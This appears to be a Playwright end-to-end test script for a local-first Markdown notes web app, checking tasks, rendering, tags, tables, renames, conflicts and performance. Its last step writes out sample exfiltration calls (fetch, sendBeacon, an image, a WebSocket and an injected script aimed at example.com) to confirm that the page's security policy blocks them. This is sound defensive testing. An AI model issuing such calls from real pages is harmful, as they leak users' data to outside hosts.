// End-to-end checks of the built notes.html.
//   node test/browser.mjs disk [screenshot-dir]    Edge, page from file://, real folder on disk
//   node test/browser.mjs chrome [screenshot-dir]  Chrome (or: msedge) with a stand-in folder
// "disk" pre-grants folder access in a throwaway Edge profile, because the permission prompt
// can't be automated. The other modes stub the picker with the browser's private file system.
import { chromium } from 'playwright-core';
import assert from 'node:assert/strict';
import { fileURLToPath, pathToFileURL } from 'node:url';
import fs from 'node:fs';
import os from 'node:os';
import nodePath from 'node:path';

const [mode = 'disk', shots] = process.argv.slice(2);
const disk = mode === 'disk';
const built = fileURLToPath(new URL('../notes.html', import.meta.url));
const vaultDir = disk && nodePath.join(fs.mkdtempSync(nodePath.join(os.tmpdir(), 'pocket-notes-')), 'vault');
if (disk) fs.mkdirSync(vaultDir);
const size = { viewport: { width: 1280, height: 820 } };
let browser, ctx;
if (disk) {
  const prof = nodePath.join(nodePath.dirname(vaultDir), 'profile'), allow = { 'file:///*,*': { setting: 1, last_modified: '13400000000000000' } };
  fs.mkdirSync(`${prof}/Default`, { recursive: true });
  fs.writeFileSync(`${prof}/Default/Preferences`, JSON.stringify({ profile: { content_settings: { exceptions: { file_system_read_guard: allow, file_system_write_guard: allow } } } }));
  ctx = browser = await chromium.launchPersistentContext(prof, { channel: 'msedge', headless: true, ...size });
} else {
  browser = await chromium.launch({ channel: mode, headless: true });
  ctx = await browser.newContext(size);
}
const page = await ctx.newPage();
page.setDefaultTimeout(4000);
const errors = [], requests = [];
page.on('pageerror', e => errors.push(e.message));
page.on('console', m => { if (m.type() === 'error') errors.push(m.text()); });
page.on('request', r => { if (/^(https?|wss?|ftp):/.test(r.url()) && !r.url().startsWith('http://localhost/')) requests.push(r.url()); });
let failed = 0;
const step = async (name, fn) => {
  try { await fn(); console.log('ok   ', name); }
  catch (e) { failed++; console.log('FAIL ', name, '\n      ', e.message.split('\n').slice(0, 12).join('\n       ')); if (shots) await page.screenshot({ path: `${shots}/fail-${failed}.png` }); }
};
const shot = n => shots && page.screenshot({ path: `${shots}/${n}.png` });
const D = n => { const d = new Date(); d.setDate(d.getDate() + n); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`; };

const welcome = `---
tags: [start]
---
# Plan

Some **bold**, *italic*, ==marked== and \`code\`, a [site](https://example.com) and [[Projects/Garden|the garden]] or [[Nowhere]].

Tagged #Work/meeting, not \`#code\` or [#linked](https://example.com).

- [ ] Call the plumber 📅 ${D(-2)}
- [x] Old thing
- plain item
  - nested item

> [!note] Remember
> Quoted line

| Item | Cost |
| ---- | ---: |
| Soil | 12   |
| Pots | 30   |

\`\`\`js
const a = 1;
\`\`\`

![remote](https://tracker.example/pixel.png)
![[dot.png]]

Last line
`;
const files = {
  'Welcome.md': welcome,
  'Projects/Garden.md': '# Garden\r\n\r\nSee [[Welcome]].\r\n- [ ] Water 🔁 every week 📅 ' + D(0) + '\r\n- [ ] Order seeds ⏫ #buy 📅 ' + D(5) + '\r\n',
  'Shop.md': '#workshop list\n',
  'Mixed.md': 'one\r\ntwo\n- [ ] mixed\r\nend',
  'Templates/Daily.md': '# {{date}}\n\n- [ ] template task\n',
  '.obsidian/app.json': '{}',
};
if (!disk) await page.addInitScript(() => {
  window.showDirectoryPicker = async () => (await navigator.storage.getDirectory()).getDirectoryHandle('vault', { create: true });
  const walk = async (p, create) => {
    const parts = p.split('/'), f = parts.pop();
    let d = await window.showDirectoryPicker();
    for (const x of parts) d = await d.getDirectoryHandle(x, { create });
    return d.getFileHandle(f, { create });
  };
  window.T = {
    put: async (p, s) => { const w = await (await walk(p, true)).createWritable(); await w.write(new Uint8Array(s)); await w.close(); },
    get: async p => { try { return new TextDecoder('utf-8', { ignoreBOM: true }).decode(await (await (await walk(p)).getFile()).arrayBuffer()); } catch (e) { return null; } },
    ls: async () => Array.fromAsync((await window.showDirectoryPicker()).keys()),
  };
});
const get = async p => {
  if (!disk) return page.evaluate(p => T.get(p), p);
  const f = nodePath.join(vaultDir, p);
  return fs.existsSync(f) ? fs.readFileSync(f, 'utf8') : null;
};
const put = async (p, s) => {
  if (!disk) return page.evaluate(([p, s]) => T.put(p, s), [p, [...Buffer.from(s)]]);
  const f = nodePath.join(vaultDir, p);
  fs.mkdirSync(nodePath.dirname(f), { recursive: true }); fs.writeFileSync(f, s);
};
const ls = async () => disk ? fs.readdirSync(vaultDir) : page.evaluate(() => T.ls());
const until = async (p, s) => { for (let i = 0; i < 50; i++) { if ((await get(p))?.includes(s)) return; await page.waitForTimeout(100); } assert.fail(`${p} never contained ${s}: ${await get(p)}`); };
/** A real directory handle, obtained by dropping the folder on the page. */
const grab = async () => {
  await page.evaluate(() => {
    document.addEventListener('dragover', e => e.preventDefault());
    document.addEventListener('drop', e => { e.preventDefault(); window.H = e.dataTransfer.items[0].getAsFileSystemHandle(); }, { once: true });
    window.showDirectoryPicker = () => window.H;
  });
  const c = await ctx.newCDPSession(page);
  for (const type of ['dragEnter', 'dragOver', 'drop']) await c.send('Input.dispatchDragEvent', { type, x: 60, y: 60, data: { items: [], files: [vaultDir], dragOperationsMask: 1 } });
};
const saved = () => page.waitForFunction(() => document.getElementById('status').textContent === 'Saved');
const openNote = async n => { await page.locator('#tree .file', { hasText: new RegExp(`^${n}$`) }).click(); await page.waitForFunction(n => document.querySelector('.title')?.value === n, n); };

if (disk) await page.goto(pathToFileURL(built).href);
else {
  await page.route('http://localhost/**', r => r.fulfill({ contentType: 'text/html', body: fs.readFileSync(built, 'utf8') }));
  await page.goto('http://localhost/');
}
await step('starts under its own security policy', async () => {
  await page.getByRole('button', { name: 'Open a folder' }).waitFor();
  assert.equal(errors.length, 0, errors.join('\n'));
});
for (const [p, s] of Object.entries(files)) await put(p, s);
await put('attachments/dot.png', Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64'));
await put('Latin.md', Buffer.from([0x63, 0x61, 0x66, 0xe9]));
if (disk) await grab();
await step('opens a folder and lists tasks across notes', async () => {
  await page.getByRole('button', { name: 'Open a folder' }).click();
  await page.getByRole('heading', { name: 'Tasks' }).waitFor();
  const t = await page.locator('#tlist').innerText();
  for (const s of ['Overdue', 'Call the plumber', 'Today', 'Water', 'Next 7 days', 'Order seeds', 'No date', 'mixed']) assert.ok(t.includes(s), `${s} missing in\n${t}`);
  assert.ok(!t.includes('template task')); assert.ok(!t.includes('Old thing'));
  await shot('tasks');
});
await step('completing a repeating task writes the next one and keeps CRLF', async () => {
  await page.getByRole('checkbox', { name: 'Complete: Water' }).click();
  await until('Projects/Garden.md', '[x]');
  assert.equal(await get('Projects/Garden.md'), files['Projects/Garden.md'].replace(/- \[ \] Water.*\r\n/, `- [ ] Water 🔁 every week 📅 ${D(7)}\r\n- [x] Water 🔁 every week 📅 ${D(0)} ✅ ${D(0)}\r\n`));
});
await step('mixed line endings are preserved byte for byte', async () => {
  await page.getByRole('checkbox', { name: 'Complete: mixed' }).click();
  await until('Mixed.md', '[x]');
  assert.equal(await get('Mixed.md'), `one\r\ntwo\n- [x] mixed ✅ ${D(0)}\r\nend`);
});
await step('adds a task with a due date to the inbox', async () => {
  await page.getByLabel('New task').fill('Buy milk'); await page.getByLabel('Due date').first().fill(D(1));
  await page.getByRole('button', { name: 'Add', exact: true }).click();
  await page.getByText('Buy milk').waitFor();
  assert.equal(await get('Inbox.md'), `- [ ] Buy milk 📅 ${D(1)}\n`);
});
await step('renders Markdown without its syntax, and opening changes nothing', async () => {
  await openNote('Welcome');
  await page.locator('.md-table').waitFor();
  const t = await page.locator('.cm-content').innerText();
  for (const s of ['**', '==', '[[', '](', '# Plan', '- [ ]', '| Item']) assert.ok(!t.includes(s), `raw ${s} visible in\n${t}`);
  assert.ok(t.includes('the garden'));
  assert.equal(await page.locator('.link.missing').count(), 1);
  await page.locator('.md-image img').waitFor();
  assert.ok(t.includes('Web image not loaded'));
  await shot('note');
  assert.equal(await get('Welcome.md'), welcome);
});
await step('tags show as pills and clicking one finds its notes', async () => {
  assert.deepEqual(await page.locator('.cm-content .md-tag').allInnerTexts(), ['#Work/meeting']);
  await page.locator('.md-tag').click();
  assert.equal(await page.locator('#search').inputValue(), '#Work/meeting');
  assert.deepEqual(await page.locator('#tree .hit').evaluateAll(b => b.map(x => x.firstChild.textContent)), ['Welcome']);
  await page.locator('#search').fill('#WORK');  // nested and any case, but not #workshop
  assert.deepEqual(await page.locator('#tree .hit').evaluateAll(b => b.map(x => x.firstChild.textContent)), ['Welcome']);
  await page.getByRole('button', { name: 'Tags', exact: true }).click();
  const list = await page.locator('#tree').innerText();
  for (const s of ['#buy\n1 note', '#start\n1 note', '#Work/meeting\n1 note', '#workshop\n1 note']) assert.ok(list.includes(s), list);
  await page.locator('.tagrow', { hasText: '#workshop' }).click();
  assert.deepEqual(await page.locator('#tree .hit').evaluateAll(b => b.map(x => x.firstChild.textContent)), ['Shop']);
  await page.locator('#search').fill('');
  await page.keyboard.press('Alt+t'); await page.getByRole('heading', { name: 'Tasks' }).waitFor();
  await page.locator('#tlist .tag', { hasText: '#buy' }).click();
  assert.equal(await page.locator('#tfilter').inputValue(), '#buy');
  assert.deepEqual(await page.locator('#tlist .what > span:first-child').allInnerTexts(), ['Order seeds #buy']);
  await shot('tags');
  await openNote('Welcome'); await page.locator('.md-table').waitFor();
});
await step('table cells edit in place', async () => {
  await page.locator('[data-cell="1-1"]').click();
  await page.keyboard.press('ControlOrMeta+a'); await page.keyboard.type('15 | 16');
  await page.keyboard.press('Tab');
  await page.waitForFunction(() => document.activeElement?.closest('[data-cell]')?.dataset.cell === '2-0');
  await page.keyboard.press('Tab'); await page.waitForFunction(() => document.activeElement?.closest('[data-cell]')?.dataset.cell === '2-1');
  await page.keyboard.press('Tab'); await page.waitForFunction(() => document.activeElement?.closest('[data-cell]')?.dataset.cell === '3-0');
  await page.keyboard.type('Seeds'); await page.keyboard.press('Escape');
  assert.equal(await page.locator('[data-cell="3-0"]').innerText(), '');
  await page.locator('[data-cell="3-0"]').click(); await page.keyboard.type('Seeds');
  await page.locator('.title').click();
  await saved(); await page.waitForTimeout(900);
  const s = await get('Welcome.md');
  assert.ok(s.includes('| Soil  | 15 \\| 16 |') && s.includes('| Seeds |'), s);
  assert.equal(s.split('| Item')[0], welcome.split('| Item')[0]); assert.equal(s.split('```js')[1], welcome.split('```js')[1]);
});
await step('an unfinished cell survives leaving by keyboard', async () => {
  await page.locator('[data-cell="3-1"]').click(); await page.keyboard.type('5 [[Mixed]]');
  await page.keyboard.press('Alt+t'); await page.getByRole('heading', { name: 'Tasks' }).waitFor();
  assert.ok((await get('Welcome.md')).includes('| Seeds | 5 [[Mixed]] |'));
  await openNote('Welcome');
  await page.locator('.md-table .link').click(); await page.waitForFunction(() => document.querySelector('.title')?.value === 'Mixed');
  await openNote('Welcome');
});
await step('checkbox in a note toggles and can be undone', async () => {
  const before = await get('Welcome.md');
  await page.locator('.cm-content .md-check').first().click(); await page.waitForTimeout(1000);
  assert.ok((await get('Welcome.md')).includes(`- [x] Call the plumber 📅 ${D(-2)} ✅ ${D(0)}`));
  await page.locator('.cm-line', { hasText: 'Last line' }).click();
  await page.keyboard.press('ControlOrMeta+z'); await page.waitForTimeout(1000);
  assert.equal(await get('Welcome.md'), before);
});
await step('typing, slash menu and [[ completion', async () => {
  await page.keyboard.press('Alt+n'); await page.getByLabel('New note').last().fill('Fresh'); await page.keyboard.press('Enter');
  await page.waitForFunction(() => document.querySelector('.title')?.value === 'Fresh' && document.activeElement.classList.contains('cm-content'));
  await page.keyboard.type('/hea'); await page.locator('.cm-tooltip-autocomplete').waitFor(); await page.waitForTimeout(150); await page.keyboard.press('Enter');
  await page.keyboard.type('Title'); await page.keyboard.press('Enter');
  await page.keyboard.type('/task'); await page.locator('.cm-tooltip-autocomplete').waitFor(); await page.waitForTimeout(150); await page.keyboard.press('Enter');
  await page.keyboard.type('do it'); await page.keyboard.press('Enter'); await page.keyboard.type('second /due tom');
  await page.locator('.cm-tooltip-autocomplete').waitFor(); await page.waitForTimeout(150); await shot('slash'); await page.keyboard.press('Enter');
  await page.keyboard.press('Enter'); await page.keyboard.press('Enter');
  await page.keyboard.type('see [[Gard'); await page.locator('.cm-tooltip-autocomplete').waitFor(); await page.waitForTimeout(150); await page.keyboard.press('Enter');
  await page.keyboard.type(' ok'); await page.waitForTimeout(1000);
  assert.equal((await get('Fresh.md')).replace(/\n+/g, '\n'), `# Title\n- [ ] do it\n- [ ] second 📅 ${D(1)}\nsee [[Garden]] ok`);
});
await step('backlinks, and rename updates links', async () => {
  await openNote('Garden');
  const t = await page.locator('#aside').innerText();
  assert.ok(t.includes('Welcome') && t.includes('Fresh'), t);
  await page.locator('.title').fill('Yard'); await page.keyboard.press('Enter');
  await page.getByText('Updated links in 2 notes.').waitFor();
  assert.equal(await get('Projects/Garden.md'), null);
  assert.ok((await get('Projects/Yard.md')).startsWith('# Garden\r\n'));
  assert.ok((await get('Fresh.md')).includes('[[Yard]]'));
  // Welcome used an explicit folder path in its link.
  assert.ok((await get('Welcome.md')).includes('[[Yard|the garden]]'));
});
await step('an outside edit never gets overwritten', async () => {
  await openNote('Fresh');
  await page.locator('.cm-line').last().click(); await page.keyboard.press('End');
  await put('Fresh.md', 'changed by someone else\n');
  await page.keyboard.type(' MINE'); await page.getByText('was also changed outside').waitFor();
  assert.equal(await get('Fresh.md'), 'changed by someone else\n');
  const copy = await get((await ls()).find(n => n.includes('conflict')));
  assert.ok(copy.endsWith('ok MINE'), copy);
});
await step('non-UTF-8 files are left alone', async () => {
  await page.locator('#tree .file', { hasText: /^Latin$/ }).click();
  await page.getByText('isn’t UTF-8').waitFor();
});
await step('daily note uses the template', async () => {
  await page.keyboard.press('Alt+d'); await page.waitForFunction(d => document.querySelector('.title')?.value === d, D(0));
  assert.equal(await get(`Daily/${D(0)}.md`), `# ${D(0)}\n\n- [ ] template task\n`);
});
await step('search finds text and delete goes to .trash', async () => {
  await page.locator('#search').fill('quoted line'); await page.locator('#tree .hit').first().click();
  await page.waitForFunction(() => document.querySelector('.title')?.value === 'Welcome');
  await page.locator('#search').fill('');
  await page.getByRole('button', { name: 'Note actions' }).click(); await page.getByRole('option', { name: /Delete note/ }).click();
  await page.getByRole('button', { name: 'Delete note' }).click(); await page.getByRole('heading', { name: 'Tasks' }).waitFor();
  assert.equal(await get('Welcome.md'), null); assert.ok((await get('.trash/Welcome.md')).startsWith('---\ntags: [start]'));
});
await step('remembers the folder after a reload', async () => {
  await page.reload(); await page.getByRole('button', { name: 'Open “vault”' }).click(); await page.locator('#tree').waitFor();
});
if (disk) await step('stays quick with 3,000 notes', async () => {
  for (let i = 0; i < 3000; i++) await put(`Big/${i % 30}/Note ${i}.md`, `# Note ${i}\n\n- [ ] task ${i} 📅 ${D(i % 40)}\n` + Array.from({ length: 12 }, (_, k) => `Text [[Note ${(i * 7 + k) % 3000}]] more words here.\n`).join(''));
  await page.evaluate(() => dispatchEvent(new Event('focus')));
  let t = Date.now();
  await page.waitForFunction(() => document.querySelectorAll('#tree .file').length > 3000, null, { timeout: 30000 });
  console.log('       first read:', Date.now() - t, 'ms');
  t = await page.evaluate(async () => { const t = performance.now(); [...document.querySelectorAll('#tree .file')].find(b => b.textContent === 'Note 77').click(); while (document.querySelector('.title')?.value !== 'Note 77') await new Promise(r => setTimeout(r, 5)); return performance.now() - t; });
  console.log('       open a note:', Math.round(t), 'ms');
  await page.locator('.cm-line').last().click();
  const lag = page.evaluate(() => new Promise(res => { let max = 0, n = 0, last = performance.now(); const f = () => { const x = performance.now(); max = Math.max(max, x - last); last = x; if (++n < 300) requestAnimationFrame(f); else res(max); }; requestAnimationFrame(f); }));
  await page.keyboard.type('typing while it autosaves', { delay: 60 });
  const worst = await lag;
  assert.equal(await page.locator('#status').innerText(), 'Saved');
  console.log('       longest pause while typing and saving:', Math.round(worst), 'ms');
  assert.ok(t < 1000 && worst < 400);
  await page.emulateMedia({ colorScheme: 'dark' }); await shot('dark');
});
await step('no page errors and no network requests', async () => {
  assert.deepEqual(errors, []); assert.deepEqual(requests, []);
});
await step('the security policy really blocks exfiltration attempts', async () => {
  const r = await page.evaluate(async () => {
    const out = {};
    out.fetch = await fetch('https://example.com/?leak').then(() => 'SENT', () => 'blocked');
    out.beacon = await new Promise(r => { document.addEventListener('securitypolicyviolation', e => r('blocked'), { once: true }); navigator.sendBeacon('https://example.com/?leak'); setTimeout(() => r('SENT'), 1500); });
    out.image = await new Promise(r => { const i = new Image(); i.onload = () => r('SENT'); i.onerror = () => r('blocked'); i.src = 'https://example.com/leak.png'; });
    out.socket = await new Promise(r => { try { const s = new WebSocket('wss://example.com'); s.onopen = () => r('SENT'); s.onerror = () => r('blocked'); } catch { r('blocked'); } });
    const s = document.createElement('script'); s.textContent = 'window.INJECTED = 1'; document.body.append(s);
    out.inject = window.INJECTED ? 'RAN' : 'blocked';
    return out;
  });
  assert.deepEqual(r, { fetch: 'blocked', beacon: 'blocked', image: 'blocked', socket: 'blocked', inject: 'blocked' });
});
await browser.close();
if (disk) fs.rmSync(nodePath.dirname(vaultDir), { recursive: true });
console.log(failed ? `\n${failed} failed` : '\nall passed');
process.exit(failed ? 1 : 0);
